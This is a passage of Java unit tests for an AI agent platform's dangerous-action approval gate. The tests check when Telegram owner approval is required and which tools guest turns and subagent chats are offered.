        var asCallee = chatUnder(other, ownersChat);

        var inTheTree = OwnerTagFixture.inChat(true, ownersChat,
                () -> runGateAsync(other, asCallee, DANGEROUS_TOOL, "{\"command\":\"echo mine\"}"));
        assertEquals(Decision.PROCEED, inTheTree.get(2, TimeUnit.SECONDS),
                "control: the same agent's call as a callee in the owner's tree goes ahead");
        assertEquals(0, server.countRequests("sendMessage"), "control: and asks no one");
        var verdict = OwnerTagFixture.inChat(true, ownersChat,
                () -> runGateAsync(other, othersChat, DANGEROUS_TOOL, "{\"command\":\"echo theirs\"}"));
        TelegramApprovalService.resolve(awaitPromptAndExtractId(), TelegramApprovalCallback.Decision.DENY, TG_USER);

        assertEquals(Decision.ABORT, verdict.get(2, TimeUnit.SECONDS));
        assertEquals(1, server.countRequests("sendMessage"), "the other agent's turn asks the owner, once");
    }

    @Test
    void aMessageQueuedOrWokenOnAnotherAgentsChatInTheGroupIsNotTheOwners() throws Exception {
        var agent = unboundAgent("gate-queue-a");
        var other = unboundAgent("gate-queue-b");
        var ownersChat = chat(conversationId(agent, "telegram", GROUP));
        var othersChat = chat(conversationId(other, "telegram", GROUP));

        // On a thread forked from the owner's turn, as a turn's thread captures them.
        var captured = OwnerTagFixture.inChat(true, ownersChat.id, () -> forked(() -> List.of(
                List.of(queuedIn(agent, ownersChat).ownerInitiated(), queuedIn(other, othersChat).ownerInitiated()),
                List.of(wokenIn(agent, ownersChat).ownerInitiated(), wokenIn(other, othersChat).ownerInitiated()))));

        assertEquals(List.of(List.of(true, false), List.of(true, false)), captured.get(5, TimeUnit.SECONDS),
                "[queued, woken] each [in the owner's chat, in another agent's chat in the group]");
    }

    @Test
    void anOwnersTagProvenInAChildsChatCountsAtItsRootAndNotInAnotherAgentsChatInTheGroup() {
        var agent = unboundAgent("gate-root-a");
        var own = conversationId(agent, "telegram", GROUP);
        var child = chatUnder(subagentOf(agent), own);
        var calleesChat = chatUnder(unboundAgent("gate-root-callee"), own);
        var othersChat = conversationId(unboundAgent("gate-root-b"), "telegram", GROUP);

        var rulings = OwnerTagFixture.inChat(true, child, () -> List.of(DangerousActionGate.ownerInitiatedIn(own),
                DangerousActionGate.ownerInitiatedIn(calleesChat), DangerousActionGate.ownerInitiatedIn(othersChat)));

        assertEquals(List.of(true, true, false), rulings, "[the root chat, a callee's chat beside the child, another "
                + "agent's chat in the group] under a tag proven in the child's chat, as a wake there binds it");
    }

    @Test
    void anInboundTagNotYetProvenCountsForNoStoredChatItsOwnKeysIncluded() {
        var dm = chat(telegramConvId(unboundAgent("gate-unproven")));

        var rulings = withTheOwnersDmTag(() -> {
            var before = List.of(DangerousActionGate.ownerInitiatedIn(dm.id), DangerousActionGate.ownerInitiatedIn(dm),
                    DangerousActionGate.ownerInitiatedIn("telegram", TG_USER));
            DangerousActionGate.proveInboundTagIn(dm);
            return List.of(before, List.of(DangerousActionGate.ownerInitiatedIn(dm.id)));
        });

        assertEquals(List.of(List.of(false, false, true), List.of(true)), rulings,
                "under the DM's inbound tag, [by id, held, keyed] for the DM before its proof, then by id after it");
    }

    @Test
    void aProofOnAThreadForkedFromTheInboundBindDoesNothing() {
        var dm = chat(telegramConvId(unboundAgent("gate-forked-proof")));

        var rulings = withTheOwnersDmTag(() -> {
            var onTheFork = forked(() -> {
                DangerousActionGate.proveInboundTagIn(dm);
                return DangerousActionGate.ownerInitiatedIn(dm.id);
            }).join();
            DangerousActionGate.proveInboundTagIn(dm);
            return List.of(onTheFork, DangerousActionGate.ownerInitiatedIn(dm.id));
        });

        assertEquals(List.of(false, true), rulings, "the DM by id after a proof [on a forked thread, on the bind's own]");
    }

    @Test
    void theKeyedReadCountsOnlyOnTheBindsOwnThread() {
        var rulings = withTheOwnersDmTag(() -> List.of(
                forked(() -> DangerousActionGate.ownerInitiatedIn("telegram", TG_USER)).join(),
                DangerousActionGate.ownerInitiatedIn("telegram", TG_USER)));

        assertEquals(List.of(false, true), rulings, "the DM's key read [on a forked thread, on the bind's own]");
    }

    /** {@code body} on a virtual thread forked from this one, inheriting its tags as a turn's forks do. */
    private static <T> CompletableFuture<T> forked(Supplier<T> body) {
        var result = new CompletableFuture<T>();
        Thread.ofVirtual().start(() -> {
            try {
                result.complete(body.get());
            } catch (Throwable t) {
                result.completeExceptionally(t);
            }
        });
        return result;
    }

    private static ConversationQueue.QueuedMessage queuedIn(Agent agent, Conversation chat) {
        return new ConversationQueue.QueuedMessage("hello", chat.channelType, chat.peerId, agent, false, List.of(), null,
                chat);
    }

    private static ConversationQueue.QueuedMessage wokenIn(Agent agent, Conversation chat) {
        return ConversationQueue.QueuedMessage.wake(chat, agent, 1L);
    }

    /** {@code id}'s conversation, loaded as a caller holding it loaded it. */
    private static Conversation chat(Long id) {
        return Tx.run(() -> (Conversation) Conversation.findById(id));
    }

    /** A chat of {@code agent} as a spawn makes one under {@code parent}: its channel and peer, linked to it. */
    private static Long chatUnder(Agent agent, Long parent) {
        return Tx.run(() -> {
            Conversation parentConv = Conversation.findById(parent);
            var conv = ConversationService.create((Agent) Agent.findById(agent.id), parentConv.channelType,
                    parentConv.peerId);
            conv.parentConversation = parentConv;
            conv.save();
            return conv.id;
        });
    }

    private static final String FILESYSTEM_TOOL = "filesystem";

    /** {@code body} under the owner's tag, bound as their Telegram DM's inbound turn binds it. */
    private static <T> T withTheOwnersDmTag(Supplier<T> body) {
        return DangerousActionGate.withOwnerInitiated(true, "telegram", TG_USER, body);
    }

    private static Set<String> intersection(Set<String> offered, Set<String> watched) {
        var kept = new TreeSet<>(offered);
        kept.retainAll(watched);
        return kept;
    }

    @Test
    void aGuestsTurnOfMainIsOfferedNoToolThatAlwaysAsksAndEveryOtherTurnStillIs() {
        var main = boundMain();
        var ownersDm = telegramConvId(main);
        var group = conversationId(main, "telegram", "-100300");
        var shop = unboundAgent("gate-guest-of-shop");
        var shopsGroup = conversationId(shop, "telegram", "-100300");

        assertEquals(List.of(List.of(true, true), List.of(false, true), List.of(true, true)),
                List.of(dangerAndSafe(offeredOnTurn(main, ownersDm, true)), dangerAndSafe(offeredOnTurn(main, group, false)),
                        dangerAndSafe(offeredOnTurn(shop, shopsGroup, false))),
                "[danger_tool, safe_tool] offered on the owner's DM of main, a guest's turn of main, "
                        + "and a guest's turn of another agent");
        var guestsPrompt = Tx.run(() -> ToolRegistry.turnDisabled(main, null, false, true));
        assertEquals(List.of(true, false), List.of(guestsPrompt.contains(DANGEROUS_TOOL), guestsPrompt.contains(SAFE_TOOL)),
                "[danger_tool, safe_tool] left out of the guest's prompt");
    }

    private static List<Boolean> dangerAndSafe(Set<String> offered) {
        return List.of(offered.contains(DANGEROUS_TOOL), offered.contains(SAFE_TOOL));
    }

    private static void shortApprovalTimeout() {
        Tx.run(() -> { ConfigService.set("telegram.approval.timeout-seconds", "1"); return null; });
        ConfigService.clearCache();
    }

    /** Main, provisioned as boot does after {@code Fixtures.deleteDatabase()}, and bound to the test bot. */
    private static Agent boundMain() {
        return Tx.run(() -> {
            var main = ConversationTagToolTest.mainAgent();
            var b = new TelegramBinding();
            b.agent = main;
            b.botToken = BOT_TOKEN;
            b.telegramUserId = TG_USER;
            b.enabled = true;
            b.save();
            return main;
        });
    }

    /** A subagent of {@code parent}, made as a spawn makes one: its own row, with no workspace, linked to {@code parent}. */
    private static Agent subagentOf(Agent parent) {
        return Tx.run(() -> AgentService.create("gate-child-of-" + parent.name, "openrouter", "gpt-4.1", null, null,
                false, Agent.findById(parent.id)));
    }

    /** A committed run of a Telegram-made task of {@code agent}, recorded as the owner's alone or not. */
    private static Long taskRun(Agent agent, Boolean ownerReadsAlone) {
        return Tx.run(() -> {
            var task = new Task();
            task.agent = Agent.findById(agent.id);
            task.name = "jf1067-" + ownerReadsAlone;
            task.description = "";
            task.type = Task.Type.IMMEDIATE;
            task.status = Task.Status.RUNNING;
            task.nextRunAt = AppClock.now();
            task.originChannel = "telegram";
            task.ownerReadsAlone = ownerReadsAlone;
            task.save();
            var run = new TaskRun();
            run.task = task;
            run.startedAt = AppClock.now();
            run.save();
            return run.id;
        });
    }

    /** The tool names a turn on {@code convId} sends the model, as {@code AgentPromptPreparer.turnTools} builds them. */
    private static Set<String> offeredOnTurn(Agent agent, Long convId, boolean ownerInitiated) {
        return OwnerTagFixture.inChat(ownerInitiated, convId, () -> offeredOnTurnAsBound(agent, convId));
    }

    /** {@link #offeredOnTurn} under whatever owner's tag the caller has bound, or none. */
    private static Set<String> offeredOnTurnAsBound(Agent agent, Long convId) {
        return Tx.run(() -> {
            Conversation conv = Conversation.findById(convId);
            var ownerReadsAlone = DangerousActionGate.ownerReadsAlone(conv);
            var names = new TreeSet<String>();
            ToolRegistry.forTurn(ToolRegistry.getToolDefsForAgent(agent, conv), ownerReadsAlone,
                            DangerousActionGate.guestTurnInMainsWorkspace(agent, conv.id))
                    .forEach(d -> names.add(d.function().name()));
            return names;
        });
    }

    private static Long conversationId(Agent agent, String channel, String peerId) {
        return Tx.run(() -> ConversationService.create((Agent) Agent.findById(agent.id), channel, peerId).id);
    }

    /** A chat of {@code agent} as a spawn in the Telegram fire of {@code taskRunId} makes one, under {@code parentConv}. */
    private static Long chatStartedBy(Long taskRunId, Agent agent, Long parentConv) {
        return Tx.run(() -> {
            var conv = ConversationService.create((Agent) Agent.findById(agent.id), "telegram", null);
            conv.parentConversation = parentConv == null ? null : Conversation.findById(parentConv);
            conv.fireTaskRunId = taskRunId;
            conv.save();
            return conv.id;
        });
    }

    /** One {@code danger_tool} call dispatched as a guest's turn does it, offered {@code offered}; the tool message's text. */
    private CompletableFuture<String> dispatchAsGuest(Agent agent, Long convId, Set<String> offered) {
        return dispatch(agent, convId, false, DANGEROUS_TOOL, "{\"command\":\"echo guest\"}", offered);
    }

    /** One {@code tool} call dispatched on a turn the owner did or did not send, offered {@code offered}; the tool message's text. */
    private CompletableFuture<String> dispatch(Agent agent, Long convId, boolean ownerInitiated, String tool, String args,
                                               Set<String> offered) {
        return OwnerTagFixture.inChat(ownerInitiated, convId,
                () -> dispatchAsBound(agent, convId, tool, args, offered));
    }

    /** {@link #dispatch} on a thread that inherits whatever owner's tag the caller has bound, or none. */
    private CompletableFuture<String> dispatchAsBound(Agent agent, Long convId, String tool, String args,
                                                      Set<String> offered) {
        var reply = new CompletableFuture<String>();
        Thread.ofVirtual().start(() -> {
            try {
                var conversation = Tx.run(() -> (Conversation) Conversation.findById(convId));
                var messages = new ArrayList<ChatMessage>();
                ParallelToolExecutor.executeToolsParallel(
                        List.of(new ToolCall("c1", "function", new FunctionCall(tool, args))),
                        agent, convId, messages, null, null, null, new AtomicBoolean(false),
                        new ConversationSink(conversation), offered);
                reply.complete((String) messages.getFirst().content());
            } catch (Throwable t) {
                reply.completeExceptionally(t);
            }
        });
        return reply;
    }
}
